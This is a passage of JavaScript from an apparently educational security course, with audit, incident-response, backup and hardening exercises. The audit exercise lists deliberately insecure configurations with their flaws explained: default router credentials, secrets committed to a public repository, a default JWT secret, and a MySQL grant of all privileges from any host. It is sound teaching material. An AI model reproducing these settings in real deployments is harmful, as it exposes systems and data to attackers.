 router:{lb:"The router",t:"Router settings",lines:["Username: admin","Password: admin","Remote management from WAN: enabled","WPS: enabled","Wi-Fi encryption: WPA2/WPA3","Guest network: isolated","Firmware: 2019 (never updated)","UPnP: enabled"],bad:{1:"The default password: the first thing anyone tries.",2:"The control panel is exposed to the internet.",3:"WPS can be cracked by guessing.",6:"Old software with known vulnerabilities.",7:"UPnP lets any internal device open ports to the outside."}},
 git:{lb:"GitHub",t:"The project's public repository on GitHub",lines:["README.md","src/app.js",".env   (DB_PASS=Sup3r!, API_KEY=sk_live_9f...)","config/prod.json   (\"jwt_secret\": \"changeme\")","package.json",".gitignore   (node_modules)","backup.sql   (a full copy of the database)"],bad:{2:"Secrets in the public repository: change them immediately (deleting isn't enough, they stay in the history).",3:"A default JWT secret: anyone can forge login tokens.",6:"The entire database published to the world!"}},
 mysql:{lb:"MySQL",t:"Database privileges",lines:["CREATE USER 'app'@'%' IDENTIFIED BY 'app';","GRANT ALL PRIVILEGES ON *.* TO 'app'@'%';","CREATE USER 'report'@'192.168.1.%' IDENTIFIED BY 'R3p!x9#kQ';","GRANT SELECT ON company.sales TO 'report'@'192.168.1.%';","-- no scheduled backups"],bad:{0:"'%' means from anywhere, and the password = the username.",1:"All privileges on all databases: the application only needs its own database.",4:"No backups: one mistake or ransomware = losing everything."}}};
L.audit=function(el){U.lab(el,"🛡 The security Audit Room: click every dangerous line");var keys=Object.keys(AUD),cur=keys[0],done={},miss=0;
 var seg=U.seg(el,keys.map(function(k){return [k,AUD[k].lb];}),cur,function(v){cur=v;load();},"case");var hdr=U.el("div","note",null,el),box=U.el("div","code auditbox",null,el),fl=U.el("ul",null,null,el);
 function load(){var a=AUD[cur],f=done[cur]=done[cur]||{};var nb=Object.keys(a.bad).length;hdr.innerHTML="<b dir=\"ltr\">"+a.t+"</b> — found"+Object.keys(f).length+" of"+nb;box.innerHTML="";fl.innerHTML="";
  a.lines.forEach(function(l,i){var d=U.el("div","aline"+(f[i]?" bad":""),esc(l),box);d.onclick=function(){if(a.bad[i]){if(!f[i]){f[i]=1;d.classList.add("bad");load();if(Object.keys(f).length===nb){U.event("secaudit",cur);}emit();}}else{miss++;d.classList.add("fine");setTimeout(function(){d.classList.remove("fine");},600);emit();}};});
  Object.keys(f).forEach(function(i){U.el("li",null,"🚩 <code dir=\"ltr\">"+esc(a.lines[i])+"</code> — "+a.bad[i],fl);});}
 function emit(){var full=keys.filter(function(k){return done[k]&&Object.keys(done[k]).length===Object.keys(AUD[k].bad).length;}).length;U.emit("audit",{full:full,miss:miss});}
 load();emit();};

/* ================= incident response ================= */
var IR=[["Preparation","A written plan, contact numbers, tested backups, and logging enabled before any incident."],["Detection and analysis","What happened? When? Which devices are affected? From the logs and alerts."],["Containment","Disconnect the infected device from the network (don't power it off: memory holds evidence), and change passwords."],["Eradication","Remove the malware, and close the hole the attacker came in through."],["Recovery","Restore systems from clean copies, and watch them closely for days."],["Lessons learned","A blameless meeting: what do we change so it doesn't happen again? Update the plan."]];
L.ir=function(el){U.lab(el,"Order the incident response stages");var order=IR.map(function(x,i){return i;}).sort(function(){return Math.random()-.5;});var list=U.el("div","irlist",null,el),fb=U.el("div","note",null,el),st={};
 function draw(){list.innerHTML="";order.forEach(function(k,pos){var r=U.el("div","irrow",'<span class="n">'+(pos+1)+'</span><b>'+IR[k][0]+'</b><small>'+IR[k][1]+'</small>',list);var up=U.el("button",null,"↑",r),dn=U.el("button",null,"↓",r);up.type=dn.type="button";up.onclick=function(){if(pos>0){order[pos]=order[pos-1];order[pos-1]=k;draw();}};dn.onclick=function(){if(pos<order.length-1){order[pos]=order[pos+1];order[pos+1]=k;draw();}};});
  var ok=order.every(function(k,i){return k===i;});fb.textContent=ok?"✓ The order is correct! This is the NIST framework most teams use.":"Reorder with the arrows until the order makes sense.";fb.style.color=ok?"var(--ok)":"";if(ok)st.order=1;U.emit("ir",st);}
 draw();
 U.el("h4",null,"Scenario: it's 9 am, the accounting files now have a .locked extension and there's a ransom note on screen. What do you do first?",el);
 var ch=[["Power off all devices immediately","bad","Powering off wipes memory and its evidence. Disconnect the network instead of powering off."],["Disconnect the infected device from the network and notify the person in charge","ok","✓ Correct: contain the spread first, while preserving the evidence."],["Pay the ransom quickly to get the files back","bad","There's no guarantee you'll get the files back, and it funds the attacker. Rely on backups."],["Reboot and try a free antivirus program","bad","The ransomware may encrypt the rest on boot. Contain first."]];
 var cs=U.el("div","seg",null,el),cf=U.el("div","note",null,el);ch.forEach(function(c){var b=U.el("button",null,c[0],cs);b.type="button";b.onclick=function(){cf.textContent=c[2];cf.style.color=c[1]==="ok"?"var(--ok)":"var(--bad)";if(c[1]==="ok"){st.first=1;U.emit("ir",st);}};});};

/* ================= backup 3-2-1 ================= */
L.backup=function(el){U.lab(el,"Backup plan: will your data survive?");
 var c=U.checks(el,[{id:"copies",label:"At least 3 copies of important data"},{id:"media",label:"On two different kinds of media (disk + NAS/tape)"},{id:"off",label:"A copy off-site or in the cloud"},{id:"imm",label:"An immutable or offline copy"},{id:"test",label:"An actual restore test every month"},{id:"auto",label:"Backups run automatically and alert on failure"}],run);
 var out=U.el("div",null,null,el),st={};
 var DIS=[["💥 The server's disk failed",function(v){return v.copies;}],["🔥 A fire in the server room",function(v){return v.off;}],["🦠 Ransomware encrypts everything on the network",function(v){return v.imm||v.off&&v.copies;}],["🤦 An employee deleted a folder a week ago",function(v){return v.copies&&v.auto;}],["😱 We discovered the backups have been corrupt for months",function(v){return v.test&&v.auto;}]];
 function run(){var v={};["copies","media","off","imm","test","auto"].forEach(function(k){v[k]=c.v(k);});var ok=0;
  out.innerHTML='<table class="t"><tr><th>Disaster</th><th>Outcome</th></tr>'+DIS.map(function(d){var s=d[1](v);if(s)ok++;return '<tr class="'+(s?"jm":"jl")+'"><td>'+d[0]+'</td><td>'+(s?"✓ We recovered the data":"✗ We lost the data")+'</td></tr>';}).join("")+'</table><p class="note">You survived'+ok+' / '+DIS.length+'</p>';st.ok=ok;U.emit("backup",st);}
 run();};

/* ================= capstone: harden the company ================= */
var CTRL=[["mfa","Two-factor MFA for every account",3],["patch","Automatic updates for systems and routers",3],["pwd","A password manager and a 14+ character policy",2],["fw","A deny-unless-allowed firewall",3],["seg","Network separation with VLANs: cameras, guests and servers",2],["edr","Endpoint protection and monitoring software",2],["backup","Tested 3-2-1 backups",3],["train","Phishing training for employees",2],["logs","Log aggregation and alerts",2],["least","Least privilege: nobody is an admin without need",2],["vpn","Access from outside via VPN only",2],["ssh","Key-only SSH, plus fail2ban",2]];
var ATK=[["Phishing that steals an admin's password",["mfa","train"]],["SSH password guessing",["ssh","fw"]],["An old vulnerability in the router",["patch","vpn"]],["Ransomware from an email attachment",["backup","edr","train"]],["A compromised camera reaching the servers",["seg","fw"]],["A disgruntled employee copying the database",["least","logs"]],["A password leaked from another site",["mfa","pwd"]],["An attacker inside for weeks without anyone noticing",["logs","edr"]]];
L.secscore=function(el){U.lab(el,"Capstone: harden the company on a limited budget");var budget=14;U.el("p","cap","Each measure has a cost (points). The budget is"+budget+" points. Choose wisely, then see which attacks you block.",el);
 var on={},list=U.el("div","ctrllist",null,el),info=U.el("div","note",null,el),out=U.el("div",null,null,el);
 CTRL.forEach(function(c){var b=U.el("button","ctrl",'<b>'+c[1]+'</b><small>cost'+c[2]+'</small>',list);b.type="button";b.onclick=function(){var used=spent();if(!on[c[0]]&&used+c[2]>budget){info.textContent="Over budget! Remove another measure.";info.style.color="var(--bad)";return;}on[c[0]]=!on[c[0]];b.classList.toggle("on",!!on[c[0]]);run();};});
 function spent(){return CTRL.reduce(function(s,c){return s+(on[c[0]]?c[2]:0);},0);}
 function run(){var used=spent(),blocked=0;info.textContent="Spent:"+used+" / "+budget;info.style.color="";
  out.innerHTML='<table class="t"><tr><th>Attack</th><th>Outcome</th></tr>'+ATK.map(function(a){var s=a[1].some(function(k){return on[k];});if(s)blocked++;return '<tr class="'+(s?"jm":"jl")+'"><td>'+a[0]+'</td><td>'+(s?"🛡 Blocked":"💥 Succeeded")+'</td></tr>';}).join("")+'</table><p class="note">You blocked'+blocked+' / '+ATK.length+(blocked===ATK.length?" 🏆 A complete defense! Note: there's no single magic measure, just layers.":"")+'</p>';
  U.emit("secscore",{blocked:blocked,used:used});}
 run();};
})();
